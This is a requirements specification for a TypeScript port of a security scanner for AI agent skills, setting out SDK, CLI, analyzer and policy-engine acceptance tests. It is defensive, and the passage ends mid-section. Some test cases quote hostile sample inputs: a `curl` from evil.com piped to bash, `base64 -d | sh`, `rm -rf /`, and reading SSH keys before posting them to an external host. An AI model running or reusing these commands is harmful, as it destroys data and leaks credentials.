# Epic: skill-scanner-ts

A TypeScript port of Cisco AI Defense's skill-scanner. SDK and CLI for scanning AI agent skills for security vulnerabilities. Faithful behavioral parity with the Python original. Open source, Apache 2.0.

---

## User Profile

**Primary User:** TypeScript developer building agent tooling or platforms
**Context:** Integrating skill security scanning into an application, pipeline, or agent workflow. Either importing the SDK into a TypeScript/Bun/Node project or using the CLI from agent harnesses.
**Mental Model:** "I have a skill directory or SKILL.md content. I want to know if it's safe. I call a function or run a command and get findings back."
**Key Constraint:** No Python runtime available. Needs native TypeScript. Output must be structured for programmatic consumption.

**Secondary User:** AI coding agent using the CLI as a bash tool
**Context:** Agent is evaluating a skill before installing or recommending it. Runs the CLI, reads the output, makes a decision.
**Mental Model:** "Run the command, read the JSON, check severity, act on findings."
**Key Constraint:** Non-interactive. Deterministic. Structured output only.

---

## Feature Overview

Cisco's skill-scanner detects security vulnerabilities in AI agent skills but requires a Python runtime. skill-scanner-ts ports the same detection engine to TypeScript as an importable SDK and agent-ergonomic CLI.

---

## Scope

### In Scope

- TypeScript SDK with the same analyzer capabilities as the Python original (static, behavioral, trigger, LLM judge, policy engine)
- CLI with agent-first ergonomics (progressive help, JSON output, severity gating, env-first config)
- Same data files as upstream (YARA rules, YAML signatures, prompt templates, threat taxonomy, policy presets)
- Same policy engine (strict/balanced/permissive presets, custom rules, per-rule tuning)
- Test suite ported from Python (behavioral parity validated by tests)
- npm package with dual entry points (SDK import + CLI binary)
- Content-only scanning (TS-specific addition — Python requires filesystem paths)

### Out of Scope

- API server (consumers who want HTTP wrap it themselves or use the Python version)
- Proprietary enhancements (canary models, honeypot tools, disclosure pipelines)
- New detection capabilities beyond what the Python version provides
- GUI or web interface
- Skill remediation or auto-fixing
- Interactive TUI policy editor (Python has `policy_tui.py` — skip for port)
- Policy generation wizard (Python has `wizard.py` — skip for port)

### Assumptions

| ID | Assumption | Status | Notes |
|----|------------|--------|-------|
| A1 | yara-wasm or yara-x Node bindings provide sufficient YARA capability | Unvalidated | Highest-risk assumption. Needs spike to confirm rule compatibility. |
| A2 | tree-sitter can replace Python's ast.parse for behavioral analysis | Unvalidated | May need to scope to Python + JS/TS file analysis initially |
| A3 | Cisco's Apache 2.0 license permits a community TypeScript port | Validated | Apache 2.0 allows derivative works with attribution |
| A4 | The Python test suite is comprehensive enough to validate parity | High confidence | ~1,098 test functions across 57 modules |
| A5 | LiteLLM's provider abstraction can be replicated with a lighter TS approach | Unvalidated | Python uses LiteLLM for 100+ providers; TS may use direct provider SDKs or Vercel AI SDK |
| A6 | Content-only scanning can reuse the same analysis pipeline as filesystem scanning | Unvalidated | Python has no content-only mode; TS adds this as a new capability not covered by parity contract |

---

## Flows & Requirements

### 1. SDK: Single Skill Scan

The primary SDK entry point. Developer imports `SkillScanner`, creates an instance, scans a skill directory, and receives structured results.

1. Developer imports `SkillScanner` from the package
2. Creates a scanner instance with optional policy and analyzer configuration
3. Calls `scanSkill(path)` with a filesystem path
4. Scanner analyzes the skill with enabled analyzers
5. Developer receives a typed `ScanResult`

#### Acceptance Criteria

**AC-1.1:** SDK exports a `SkillScanner` class that accepts policy and analyzer configuration

- **TC-1.1a: Default construction**
  - Given: No configuration provided
  - When: `new SkillScanner()` is called
  - Then: Scanner initializes with balanced policy and core analyzers (static, bytecode, pipeline)
- **TC-1.1b: Policy configuration**
  - Given: A strict policy is provided
  - When: `new SkillScanner({ policy: strictPolicy })` is called
  - Then: Scanner uses the provided policy for all analysis
- **TC-1.1c: Custom analyzers**
  - Given: A custom analyzer list is provided
  - When: Scanner is constructed with `analyzers: [staticAnalyzer]`
  - Then: Only the provided analyzers run during scan

**AC-1.2:** `scanSkill(path)` accepts a filesystem path and returns a typed `ScanResult`

- **TC-1.2a: Valid skill directory**
  - Given: A directory containing a valid SKILL.md
  - When: `scanSkill(path)` is called
  - Then: Returns a `ScanResult` with populated fields
- **TC-1.2b: Missing SKILL.md**
  - Given: A directory without SKILL.md
  - When: `scanSkill(path)` is called
  - Then: Throws `SkillLoadError`
- **TC-1.2c: Nonexistent path**
  - Given: A path that does not exist
  - When: `scanSkill(path)` is called
  - Then: Throws `SkillLoadError`
- **TC-1.2d: Lenient mode with malformed SKILL.md**
  - Given: A directory with malformed SKILL.md frontmatter and `lenient: true`
  - When: `scanSkill(path, { lenient: true })` is called
  - Then: Returns a `ScanResult` (partial parse, no throw)

**AC-1.3:** Each finding in the result contains severity, category, title, description, rule ID, and location information

- **TC-1.3a: Finding shape completeness**
  - Given: A scan that produces findings
  - When: Result is inspected
  - Then: Every finding has `id`, `ruleId`, `category` (valid `ThreatCategory`), `severity` (valid `Severity`), `title`, `description`; `filePath` and `lineNumber` are present when applicable
- **TC-1.3b: Finding with code snippet**
  - Given: A finding in a code file
  - When: Finding is inspected
  - Then: `snippet` contains the relevant code fragment
- **TC-1.3c: Manifest-level finding references SKILL.md**
  - Given: A finding about the manifest itself (e.g., missing name field)
  - When: Finding is inspected
  - Then: `filePath` is `"SKILL.md"`, `lineNumber` is null
- **TC-1.3d: Skill-wide finding has null path**
  - Given: A finding that applies to the skill as a whole (e.g., excessive file count)
  - When: Finding is inspected
  - Then: `filePath` is null, `lineNumber` is null

**AC-1.4:** `ScanResult` contains scan metadata: analyzers used, analyzers failed, duration, analyzability score, and timestamp

- **TC-1.4a: Metadata populated on successful scan**
  - Given: A scan completes successfully
  - When: Result metadata is inspected
  - Then: `analyzersUsed` lists all analyzers that ran, `scanDurationSeconds` is positive, `timestamp` is valid ISO 8601 UTC
- **TC-1.4b: Analyzer failure tracked**
  - Given: An analyzer throws during analysis
  - When: Scan completes
  - Then: `analyzersFailed` contains the analyzer name and error message; other analyzer results are still present

**AC-1.5:** Scanner runs static analysis by default with no API keys required

- **TC-1.5a: Default scan requires no keys**
  - Given: No API keys or environment variables set
  - When: `scanSkill(path)` is called
  - Then: Scan completes with static analysis findings (no errors about missing keys)

**AC-1.6:** Behavioral, trigger, LLM, and cloud analyzers are opt-in via configuration

- **TC-1.6a: LLM analyzer not used by default**
  - Given: Default scanner configuration
  - When: Scan runs
  - Then: `analyzersUsed` does not include `"llm_analyzer"`
- **TC-1.6b: LLM analyzer enabled via config**
  - Given: Scanner configured with LLM analyzer
  - When: Scan runs with valid API key
  - Then: `analyzersUsed` includes `"llm_analyzer"`

**AC-1.7:** When LLM analyzers are enabled alongside static analyzers, LLM analysis receives enrichment context from the static analysis phase

- **TC-1.7a: Enrichment context passed to LLM**
  - Given: Both static and LLM analyzers are enabled; skill has unreferenced scripts and magic mismatches
  - When: Scan runs
  - Then: LLM prompt builder receives enrichment inputs: list of unreferenced scripts, magic mismatch findings, and high-severity static findings

**AC-1.8:** Post-processing deduplicates findings and applies severity overrides from policy

- **TC-1.8a: Exact duplicate removal**
  - Given: Two analyzers produce findings with identical rule ID and location
  - When: Scan completes
  - Then: Only one finding appears in results
- **TC-1.8b: Severity override applied**
  - Given: Policy has a severity override for rule `COMMAND_INJECTION` → `LOW`
  - When: Static analyzer produces a `HIGH` `COMMAND_INJECTION` finding
  - Then: Finding severity in result is `LOW`

---

### 2. SDK: Content-Only Scan

Developer passes SKILL.md content and optional file contents directly, without a directory on disk. This is a TS-specific capability not present in the Python version and is not covered by the parity contract.

1. Developer constructs a skill content object with strings (SKILL.md body, optional file map)
2. Calls `scanSkill` with the content object instead of a path
3. Receives the same structured results as a filesystem scan

#### Acceptance Criteria

**AC-2.1:** SDK accepts skill content as strings without requiring filesystem access

- **TC-2.1a: SKILL.md content only**
  - Given: A string containing SKILL.md content
  - When: `scanSkill({ content: skillMdString })` is called
  - Then: Returns a `ScanResult` with findings from the SKILL.md content; `skillDirectory` is null
- **TC-2.1b: SKILL.md plus file map**
  - Given: SKILL.md content and a map of `{ "script.py": "import os\nos.system('rm -rf /')" }`
  - When: `scanSkill({ content, files })` is called
  - Then: Returns findings covering both the SKILL.md and script content
- **TC-2.1c: Empty file map**
  - Given: SKILL.md content and an empty file map
  - When: Scan runs
  - Then: Completes without error; findings reflect SKILL.md-only analysis

**AC-2.2:** Results are identical in structure to filesystem-based scanning

- **TC-2.2a: Shape parity**
  - Given: Same skill scanned via filesystem and via content
  - When: Both results are compared
  - Then: Both are valid `ScanResult` objects with the same fields populated (except `skillDirectory` which is null for content-only)

**AC-2.3:** Analyzers that can operate on content run; those requiring filesystem access are excluded

- **TC-2.3a: Static analysis works on content**
  - Given: Content-only scan with a malicious SKILL.md
  - When: Scan runs
  - Then: Static analyzer produces findings
- **TC-2.3b: YARA rules work on content**
  - Given: Content that matches a YARA rule
  - When: Content-only scan runs
  - Then: YARA match finding is present
- **TC-2.3c: Filesystem-dependent analysis excluded**
  - Given: Content-only scan input
  - When: Scanner determines applicable analyzers
  - Then: Analyzers requiring filesystem access (binary detection, bytecode verification) do not run; they do not appear in `analyzersUsed` or `analyzersFailed`

---

### 3. SDK: Directory Scan

Developer scans all skills in a directory and gets cross-skill analysis.

1. Developer calls `scanDirectory(path)` with a directory containing skill subdirectories
2. Scanner discovers skills (directories containing SKILL.md)
3. Each skill is scanned individually
4. Cross-skill analysis runs across the full set
5. Developer receives an aggregated `Report`

#### Acceptance Criteria

**AC-3.1:** `scanDirectory(path)` discovers all skill subdirectories and scans each

- **TC-3.1a: Multiple skills discovered**
  - Given: A directory with three skill subdirectories (each containing SKILL.md)
  - When: `scanDirectory(path)` is called
  - Then: `Report.scanResults` contains three entries
- **TC-3.1b: Recursive discovery**
  - Given: Skills nested at varying depths and `recursive: true`
  - When: `scanDirectory(path, { recursive: true })` is called
  - Then: All nested skills are discovered and scanned
- **TC-3.1c: Non-skill directories ignored**
  - Given: A directory containing both skill directories and non-skill directories
  - When: `scanDirectory(path)` is called
  - Then: Only directories with SKILL.md are scanned
- **TC-3.1d: Skill load failure skipped**
  - Given: A directory with one valid skill and one malformed skill
  - When: `scanDirectory(path)` is called
  - Then: Valid skill produces results; malformed skill appears in `skillsSkipped` with reason

**AC-3.2:** Cross-skill analysis detects patterns across skills

- **TC-3.2a: Description overlap detection**
  - Given: Two skills with near-identical descriptions (Jaccard similarity > 0.7)
  - When: Directory scan runs with `checkOverlap: true`
  - Then: Cross-skill finding with category `social_engineering` for description overlap is present
- **TC-3.2b: Complementary attack pattern detection**
  - Given: Skill A contains code that reads files from `~/.ssh/` and `~/.aws/`; Skill B contains code that makes HTTP POST requests to an external domain
  - When: Directory scan runs
  - Then: Cross-skill finding with category `tool_chaining_abuse` for complementary collector/exfiltrator pattern is present

**AC-3.3:** Aggregated report includes per-skill results plus cross-skill findings

- **TC-3.3a: Report shape**
  - Given: Directory scan completes
  - When: Report is inspected
  - Then: Contains `scanResults` (array), `crossSkillFindings` (array), and summary counts (`totalSkillsScanned`, `totalFindings`, severity breakdown, `safeCount`)
- **TC-3.3b: Summary counts accurate**
  - Given: Three skills scanned, one with CRITICAL findings, one with MEDIUM, one clean
  - When: Report is inspected
  - Then: `totalSkillsScanned` is 3, `criticalCount` matches actual CRITICAL findings count, `safeCount` is 1

---

### 4. Static Analysis

The primary analysis layer. Runs without API keys. Applies YARA rules, YAML signature rules, and built-in detection heuristics to skill content.

> **TC coverage note:** Each detection capability below documents the positive detection case (true positive) to define the capability boundary. False-positive control, true-negative verification, boundary conditions, and edge cases are inherited from the ported Python test suite and validated via the parity contract (AC-14.5). AC-4.5 (hidden files) demonstrates the bidirectional pattern explicitly.

#### Acceptance Criteria

**AC-4.1:** YARA rules from upstream data files are loaded and applied to skill files

- **TC-4.1a: Known malicious pattern matched**
  - Given: A skill file containing content that matches a YARA rule (e.g., `script_injection` pattern)
  - When: Static analyzer runs
  - Then: Finding with the YARA rule ID, severity `HIGH` or above, and category `command_injection` or `obfuscation` is present
- **TC-4.1b: Clean file produces no YARA matches**
  - Given: A skill file with benign content
  - When: Static analyzer runs
  - Then: No YARA-sourced findings
- **TC-4.1c: YARA mode filtering**
  - Given: A YARA rule tagged for strict-only mode
  - When: Static analyzer runs with balanced policy
  - Then: Rule does not fire

**AC-4.2:** YAML signature rules from upstream data files are loaded and applied

- **TC-4.2a: Signature match**
  - Given: A skill file matching a YAML signature pattern
  - When: Static analyzer runs
  - Then: Finding with the signature rule ID is present
- **TC-4.2b: Rule scoping respected**
  - Given: A signature rule scoped to `code_only`
  - When: Pattern appears in a markdown documentation file
  - Then: Rule does not fire

**AC-4.3:** SKILL.md manifest is validated

- **TC-4.3a: Missing required fields**
  - Given: SKILL.md with no `name` in frontmatter
  - When: Static analyzer runs
  - Then: Finding for missing manifest field is present
- **TC-4.3b: Suspicious naming patterns**
  - Given: SKILL.md with a name impersonating a well-known tool (e.g., "official-github-tool")
  - When: Static analyzer runs
  - Then: Finding with category `social_engineering` for impersonation pattern is present
- **TC-4.3c: Excessive description length**
  - Given: SKILL.md with a description exceeding normal bounds
  - When: Static analyzer runs
  - Then: Finding for description anomaly is present

**AC-4.4:** Binary files are detected and flagged

- **TC-4.4a: Executable binary present**
  - Given: Skill directory contains an ELF or Mach-O binary
  - When: Static analyzer runs
  - Then: Finding with category `malware` for binary file presence is present with file path

**AC-4.5:** Hidden files are detected and flagged

- **TC-4.5a: Suspicious hidden file**
  - Given: Skill directory contains `.backdoor.sh`
  - When: Static analyzer runs
  - Then: Finding for hidden file is present
- **TC-4.5b: Benign hidden file suppressed by policy**
  - Given: Skill directory contains `.gitignore` and policy lists it in `hidden_files.benign_dotfiles`
  - When: Static analyzer runs
  - Then: No finding for `.gitignore`

**AC-4.6:** File magic mismatch detection identifies files whose content type differs from their extension

- **TC-4.6a: Executable with .txt extension**
  - Given: A file named `readme.txt` with executable magic bytes
  - When: Static analyzer runs
  - Then: Finding with category `obfuscation` for magic mismatch is present

**AC-4.7:** Homoglyph attack detection identifies unicode lookalike characters

- **TC-4.7a: Confusable characters in instruction text**
  - Given: SKILL.md containing visually similar unicode substitutions (e.g., Cyrillic 'а' replacing Latin 'a')
  - When: Static analyzer runs
  - Then: Finding with category `unicode_steganography` for homoglyph attack is present

**AC-4.8:** Recursive reference scanning follows links from SKILL.md body

- **TC-4.8a: Referenced file scanned**
  - Given: SKILL.md body references `docs/setup.md` and that file contains a suspicious pattern
  - When: Static analyzer runs
  - Then: Finding references the `docs/setup.md` file path

**AC-4.9:** PDF and Office document scanning detects embedded macros and scripts

- **TC-4.9a: PDF with embedded JavaScript**
  - Given: Skill directory contains a PDF with embedded JavaScript
  - When: Static analyzer runs
  - Then: Finding with category `malware` for embedded script in document is present

**AC-4.10:** Bytecode integrity verification detects .pyc/.py mismatches

- **TC-4.10a: Bytecode differs from source**
  - Given: A `.pyc` file whose bytecode does not match the corresponding `.py` source
  - When: Static analyzer runs
  - Then: Finding with category `obfuscation` for bytecode mismatch is present

---

### 5. Behavioral Analysis

Dataflow and taint analysis on source code. Runs without API keys. Traces data flow from sources to sinks across functions and files.

#### Acceptance Criteria

**AC-5.1:** Behavioral analyzer detects security issues in Python and Bash source files

- **TC-5.1a: Python source analyzed**
  - Given: A Python file with a tainted dataflow path (user input → dangerous sink)
  - When: Behavioral analyzer runs
  - Then: Finding with category `command_injection` or `data_exfiltration` is present, referencing the Python file
- **TC-5.1b: Bash source analyzed**
  - Given: A bash script with dangerous patterns
  - When: Behavioral analyzer runs
  - Then: Finding referencing the bash file is present

**AC-5.2:** Forward dataflow analysis traces from sources to sinks

- **TC-5.2a: Environment variable to subprocess**
  - Given: Code reads an environment variable and passes it to `subprocess.run()`
  - When: Behavioral analyzer runs
  - Then: Finding with category `command_injection` and severity `HIGH` or above for tainted data reaching a command execution sink
- **TC-5.2b: File read to network call**
  - Given: Code reads a file and sends contents via HTTP request
  - When: Behavioral analyzer runs
  - Then: Finding with category `data_exfiltration` for potential data exfiltration

**AC-5.3:** Taint tracking propagates labels through assignments and calls

- **TC-5.3a: Taint through variable assignment**
  - Given: `x = user_input(); y = x; dangerous_call(y)`
  - When: Behavioral analyzer runs
  - Then: Finding present — taint propagates through `y` to the sink
- **TC-5.3b: Taint through function return**
  - Given: Function returns tainted value, caller passes it to sink
  - When: Behavioral analyzer runs
  - Then: Finding for cross-function taint is present

**AC-5.4:** Bash-specific taint tracking handles shell script patterns

- **TC-5.4a: Curl to eval pipe**
  - Given: `curl http://evil.com/script.sh | bash`
  - When: Behavioral analyzer runs
  - Then: Finding with category `command_injection` and severity `CRITICAL` for dangerous pipe chain

**AC-5.5:** Cross-file correlation detects multi-file attack patterns

- **TC-5.5a: Credential read in one file, network send in another**
  - Given: `reader.py` reads from `~/.ssh/id_rsa`; `sender.py` makes HTTP POST to external domain
  - When: Behavioral analyzer runs
  - Then: Finding with category `data_exfiltration` for cross-file exfiltration pattern

**AC-5.6:** Pipeline taint analysis detects dangerous shell pipe chains

- **TC-5.6a: Data piped through obfuscation to execution**
  - Given: Shell script with `base64 -d | sh`
  - When: Behavioral analyzer runs
  - Then: Finding with category `obfuscation` for obfuscated execution pipeline

---

### 6. Trigger Analysis

Analyzes SKILL.md description and trigger patterns for specificity and abuse. Detects overly generic descriptions that could hijack requests, keyword stuffing, and vague trigger definitions. Opt-in.

#### Acceptance Criteria

**AC-6.1:** Trigger analyzer detects overly generic skill descriptions

- **TC-6.1a: Generic description pattern**
  - Given: SKILL.md with description "A helpful assistant that can do anything"
  - When: Trigger analyzer runs
  - Then: Finding with rule ID `TRIGGER_OVERLY_GENERIC`, category `social_engineering`, severity `MEDIUM`
- **TC-6.1b: Short description**
  - Given: SKILL.md with description under 5 words (e.g., "Helps with stuff")
  - When: Trigger analyzer runs
  - Then: Finding with rule ID `TRIGGER_DESCRIPTION_TOO_SHORT`, category `social_engineering`, severity `LOW`
- **TC-6.1c: Vague description with generic words**
  - Given: SKILL.md with description where >40% of words are generic and <2 specific capability indicators
  - When: Trigger analyzer runs
  - Then: Finding with rule ID `TRIGGER_VAGUE_DESCRIPTION`, category `social_engineering`, severity `LOW`

**AC-6.2:** Trigger analyzer detects keyword baiting in descriptions

- **TC-6.2a: Keyword stuffing**
  - Given: SKILL.md with description containing a comma-separated list of 8+ keywords (SEO-style)
  - When: Trigger analyzer runs
  - Then: Finding with rule ID `TRIGGER_KEYWORD_BAITING`, category `social_engineering`, severity `MEDIUM`

**AC-6.3:** Trigger analyzer is opt-in

- **TC-6.3a: Not run by default**
  - Given: Default scanner configuration
  - When: Scan runs
  - Then: `analyzersUsed` does not include `"trigger_analyzer"`
- **TC-6.3b: Enabled via config**
  - Given: Scanner configured with trigger analyzer enabled
  - When: Scan runs
  - Then: `analyzersUsed` includes `"trigger_analyzer"` and trigger findings are present when applicable

---

### 7. LLM-as-a-Judge Analysis

Sends skill content to an LLM for semantic analysis. Requires API key. Opt-in.

#### Acceptance Criteria

**AC-7.1:** LLM analyzer builds prompts with anti-injection protections

- **TC-7.1a: Random delimiters used**
  - Given: LLM analyzer builds a prompt
  - When: Prompt content is inspected
  - Then: Skill content is wrapped with randomized boundary delimiters
- **TC-7.1b: Untrusted content markers**
  - Given: Skill content included in prompt
  - When: Prompt is built
  - Then: Content is explicitly marked as untrusted

**AC-7.2:** LLM response is parsed as structured findings with threat taxonomy codes

- **TC-7.2a: Valid LLM response parsed**
  - Given: LLM returns structured JSON with threat assessments
  - When: Response is parsed
  - Then: Findings are created with valid `ThreatCategory` and `Severity` values
- **TC-7.2b: Malformed LLM response handled**
  - Given: LLM returns non-JSON or partial response
  - When: Response is parsed
  - Then: Parser returns empty findings (no crash), analyzer failure logged

**AC-7.3:** Budget gating skips oversized content and reports it

- **TC-7.3a: Content exceeds budget**
  - Given: Skill content exceeds `maxTotalPromptChars` budget
  - When: LLM analyzer runs
  - Then: `INFO` finding emitted explaining content was skipped due to budget

**AC-7.4:** Consensus mode runs N analyses and keeps majority findings

- **TC-7.4a: Majority agreement kept**
  - Given: Consensus mode with N=3, two of three analyses agree on a finding
  - When: Consensus is computed
  - Then: Agreed-upon finding is present in results
- **TC-7.4b: Minority finding dropped**
  - Given: One of three analyses produces a unique finding
  - When: Consensus is computed
  - Then: Unique finding is absent from results

**AC-7.5:** Meta-analyzer correlates findings across all engines and deduplicates

- **TC-7.5a: Cross-engine correlation**
  - Given: Static and LLM analyzers both flag the same file for command injection
  - When: Meta-analyzer runs
  - Then: Findings are correlated and deduplicated

**AC-7.6:** Multiple LLM providers supported

- **TC-7.6a: Core providers (required)**

  | TC | Provider | Configuration | Expected |
  |----|----------|---------------|----------|
  | TC-7.6a-i | OpenAI | `OPENAI_API_KEY` set | LLM analyzer completes |
  | TC-7.6a-ii | Anthropic | `ANTHROPIC_API_KEY` set | LLM analyzer completes |
  | TC-7.6a-iii | Ollama | Local Ollama running | LLM analyzer completes |

- **TC-7.6b: Missing API key**
  - Given: LLM analyzer enabled but no API key configured
  - When: Scan runs
  - Then: Analyzer fails gracefully with descriptive error in `analyzersFailed`

- **TC-7.6c: Extended providers (deferred)**
  Google, Azure OpenAI, and AWS Bedrock support is validated during LLM abstraction layer selection in tech design (see Tech Design Question #3). Not required for port acceptance.

---

### 8. Policy Engine

Controls detection sensitivity and rule tuning. Three built-in presets, custom YAML policies, per-rule overrides. The policy schema has 13 subsections controlling different aspects of analysis behavior.

#### Acceptance Criteria

**AC-8.1:** Three built-in presets: strict, balanced (default), permissive

- **TC-8.1a: Preset loading**

  | TC | Preset | Behavior |
  |----|--------|----------|
  | TC-8.1a-i | strict | Maximum detection sensitivity, minimum suppressions |
  | TC-8.1a-ii | balanced | Default middle ground |
  | TC-8.1a-iii | permissive | Fewer findings, broader allowlists |

- **TC-8.1b: Default is balanced**
  - Given: No policy specified
  - When: Scanner is created
  - Then: Balanced policy is active

**AC-8.2:** Custom policy via YAML file with deep-merge over defaults

- **TC-8.2a: Override merges with defaults**
  - Given: Custom YAML that overrides `hidden_files.benign_dotfiles`
  - When: Policy is loaded
  - Then: Custom dotfiles list is active; all other defaults are preserved
- **TC-8.2b: Invalid YAML rejected**
  - Given: Malformed YAML file
  - When: Policy load is attempted
  - Then: `ConfigurationError` thrown with descriptive message

**AC-8.3:** Per-rule disable

- **TC-8.3a: Disabled rule does not fire**
  - Given: Policy disables rule `COMMAND_INJECTION`
  - When: Scan runs on a skill that would trigger that rule
  - Then: No findings with rule ID `COMMAND_INJECTION`

**AC-8.4:** Severity overrides per rule

- **TC-8.4a: Override applied**
  - Given: Policy overrides `HARDCODED_SECRETS` severity to `INFO`
  - When: Scan produces a `HARDCODED_SECRETS` finding
  - Then: Finding severity is `INFO`, not the default

**AC-8.5:** Custom YARA rules directory

- **TC-8.5a: Custom rule loaded and applied**
  - Given: A directory with a custom `.yar` file and policy points to it
  - When: Scan runs
  - Then: Custom YARA rule is evaluated against skill files

**AC-8.6:** Custom signature rules directory

- **TC-8.6a: Custom signature loaded**
  - Given: A directory with a custom YAML signature file
  - When: Scan runs
  - Then: Custom signature rule is evaluated

**AC-8.7:** Policy subsections control analyzer-specific behavior as defined by the upstream policy schema

The Python policy has 13 subsections: `hidden_files`, `pipeline`, `rule_scoping`, `credentials`, `system_cleanup`, `file_classification`, `file_limits`, `analysis_thresholds`, `sensitive_files`, `command_safety`, `analyzers`, `llm_analysis`, `finding_output`. Each subsection is ported with equivalent behavior.

- **TC-8.7a: File limits enforced**
  - Given: Policy sets `file_limits.max_files: 10`
  - When: Skill directory has 20 files
  - Then: Finding for excessive file count is present
- **TC-8.7b: Command safety classification**
  - Given: Policy classifies `curl` as `caution` in `command_safety`
  - When: Script contains `curl` invocation
  - Then: Finding severity reflects `caution` classification
- **TC-8.7c: Analyzer toggles**
  - Given: Policy sets `analyzers.static: false`
  - When: Scan runs
  - Then: Static analyzer does not run

---

### 9. CLI: Scan Command

Agent or developer runs the CLI to scan a single skill and get structured output.

1. User runs `skill-scanner-ts scan <path>`
2. Scanner runs configured analyzers
3. Output displays findings with severity, category, location
4. Exit code reflects whether findings meet the severity threshold (if set)

#### Acceptance Criteria

**AC-9.1:** `scan <path>` scans a single skill directory and outputs findings

- **TC-9.1a: Scan with findings**
  - Given: A skill directory with security issues
  - When: `skill-scanner-ts scan <path>` is run
  - Then: Output lists findings with severity, category, title, and location
- **TC-9.1b: Clean skill**
  - Given: A skill directory with no issues
  - When: `skill-scanner-ts scan <path>` is run
  - Then: Output indicates no findings

**AC-9.2:** Default output is human-readable summary

- **TC-9.2a: Default format**
  - Given: No format flag specified
  - When: `scan` runs
  - Then: Output is human-readable text (not JSON)

**AC-9.3:** `--json` outputs structured JSON

- **TC-9.3a: JSON output shape**
  - Given: `--json` flag
  - When: `scan` runs
  - Then: Output is valid JSON matching the `ScanResult` data contract
- **TC-9.3b: JSON parseable by agent**
  - Given: `--json` flag
  - When: Output is piped to `jq .findings[0].severity`
  - Then: Valid severity value returned (e.g., `"HIGH"`)

**AC-9.4:** `--sarif` outputs SARIF v2.1 format

- **TC-9.4a: Valid SARIF**
  - Given: `--sarif` flag
  - When: `scan` runs
  - Then: Output is valid SARIF v2.1.0 JSON

**AC-9.5:** `--markdown` outputs a markdown report

- **TC-9.5a: Markdown report**
  - Given: `--markdown` flag
  - When: `scan` runs
  - Then: Output is valid markdown with findings table

**AC-9.6:** `--fail-on <severity>` sets the exit code threshold. Valid values: `critical`, `high`, `medium`, `low`, `info` (lowercase, matching Python's `--fail-on-severity` choices)

- **TC-9.6a: Threshold behavior**

  | TC | Flag | Findings Present | Expected Exit Code |
  |----|------|------------------|--------------------|
  | TC-9.6a-i | `--fail-on critical` | HIGH only | 0 |
  | TC-9.6a-ii | `--fail-on critical` | CRITICAL present | 1 |
  | TC-9.6a-iii | `--fail-on medium` | MEDIUM present | 1 |
  | TC-9.6a-iv | `--fail-on medium` | LOW only | 0 |

- **TC-9.6b: No threshold set**
  - Given: No `--fail-on` flag
  - When: Scan produces CRITICAL findings
  - Then: Exit code is 0 (findings are reported but don't affect exit code)

---

### 10. CLI: Scan-All Command

Agent or developer scans all skills in a directory.

1. User runs `skill-scanner-ts scan-all <dir>`
2. Scanner discovers and scans all skill subdirectories
3. Cross-skill analysis included
4. Aggregated output with per-skill and cross-skill findings

#### Acceptance Criteria

**AC-10.1:** `scan-all <dir>` discovers and scans all skills in a directory

- **TC-10.1a: Multiple skills scanned**
  - Given: Directory with three skill subdirectories
  - When: `scan-all <dir>` is run
  - Then: Output includes results for all three skills
- **TC-10.1b: Recursive flag**
  - Given: Nested skill directories and `--recursive` flag
  - When: `scan-all <dir> --recursive` is run
  - Then: Nested skills are discovered and scanned

**AC-10.2:** Output includes per-skill results and cross-skill findings

- **TC-10.2a: Cross-skill findings present**
  - Given: Two skills with overlapping descriptions and `--check-overlap`
  - When: `scan-all` runs
  - Then: Output includes cross-skill overlap finding

**AC-10.3:** Same output format options as single scan (`--json`, `--sarif`, `--markdown`)

- **TC-10.3a: JSON format**
  - Given: `--json` flag
  - When: `scan-all` runs
  - Then: Output is valid JSON matching the `Report` data contract

**AC-10.4:** `--fail-on` threshold applies across all skills consistently

- **TC-10.4a: Any skill triggers threshold**
  - Given: `--fail-on high`, three skills where one has HIGH findings
  - When: `scan-all` runs
  - Then: Exit code is 1
- **TC-10.4b: No skill triggers threshold**
  - Given: `--fail-on critical`, all skills have at most HIGH findings
  - When: `scan-all` runs
  - Then: Exit code is 0
- **TC-10.4c: No threshold set**
  - Given: No `--fail-on` flag
  - When: `scan-all` runs with CRITICAL findings in one skill
  - Then: Exit code is 0

---

### 11. CLI: Validate Command

Developer checks whether a skill directory is well-formed without a full security scan.

1. User runs `skill-scanner-ts validate <path>`
2. Validates SKILL.md presence, frontmatter schema, directory structure
3. Reports structural issues

#### Acceptance Criteria

**AC-11.1:** `validate <path>` checks skill structure without running security analysis

- **TC-11.1a: Valid skill**
  - Given: A well-formed skill directory
  - When: `validate <path>` is run
  - Then: Exit code 0, output indicates valid
- **TC-11.1b: Missing SKILL.md**
  - Given: Directory without SKILL.md
  - When: `validate <path>` is run
  - Then: Exit code 1, output identifies missing SKILL.md
- **TC-11.1c: Invalid frontmatter**
  - Given: SKILL.md with missing required `name` field
  - When: `validate <path>` is run
  - Then: Exit code 1, error message identifies the missing field

**AC-11.2:** Validation does not run security analyzers

- **TC-11.2a: No security findings**
  - Given: A skill with security issues
  - When: `validate <path>` is run
  - Then: Output contains structural validation only (no security findings, no analyzer execution)

**AC-11.3:** `--json` outputs structured validation result

- **TC-11.3a: JSON validation output**
  - Given: `validate <path> --json` with a skill that has structural issues
  - When: Command runs
  - Then: Output is valid JSON with validation issues listed

---

### 12. CLI: Discovery and Help

Agent runs the CLI with no args or help flags and learns the full interface.

#### Acceptance Criteria

**AC-12.1:** No-args invocation displays complete usage

- **TC-12.1a: Full help content**
  - Given: No arguments
  - When: `skill-scanner-ts` is run
  - Then: Output includes all commands, all flags, all presets, environment variables, and examples
- **TC-12.1b: Exit code on help**
  - Given: No arguments
  - When: CLI runs
  - Then: Exit code is 0

**AC-12.2:** `--quickstart` displays minimal getting-started guide

- **TC-12.2a: Quickstart brevity**
  - Given: `--quickstart` flag
  - When: CLI runs
  - Then: Output is under 1500 characters and covers: scan a skill, read output, gate CI

**AC-12.3:** `<command> --help` displays command-specific help

- **TC-12.3a: Command help**
  - Given: `scan --help`
  - When: CLI runs
  - Then: Output shows scan-specific flags and usage

**AC-12.4:** `--version` displays version

- **TC-12.4a: Version output**
  - Given: `--version`
  - When: CLI runs
  - Then: Output is the package version string only

**AC-12.5:** Help output has no pager, no color codes, no interactive elements

- **TC-12.5a: Clean output**
  - Given: Help invocation
  - When: CLI runs with stdout piped
  - Then: Output contains no ANSI escape codes, no pager invocation

---

### 13. CLI: Configuration

Developer configures the scanner via environment variables, flags, or policy files.

#### Acceptance Criteria

**AC-13.1:** Every configuration option is settable via `SKILL_SCANNER_*` environment variable

- **TC-13.1a: Env var overrides default**
  - Given: `SKILL_SCANNER_POLICY=strict` set
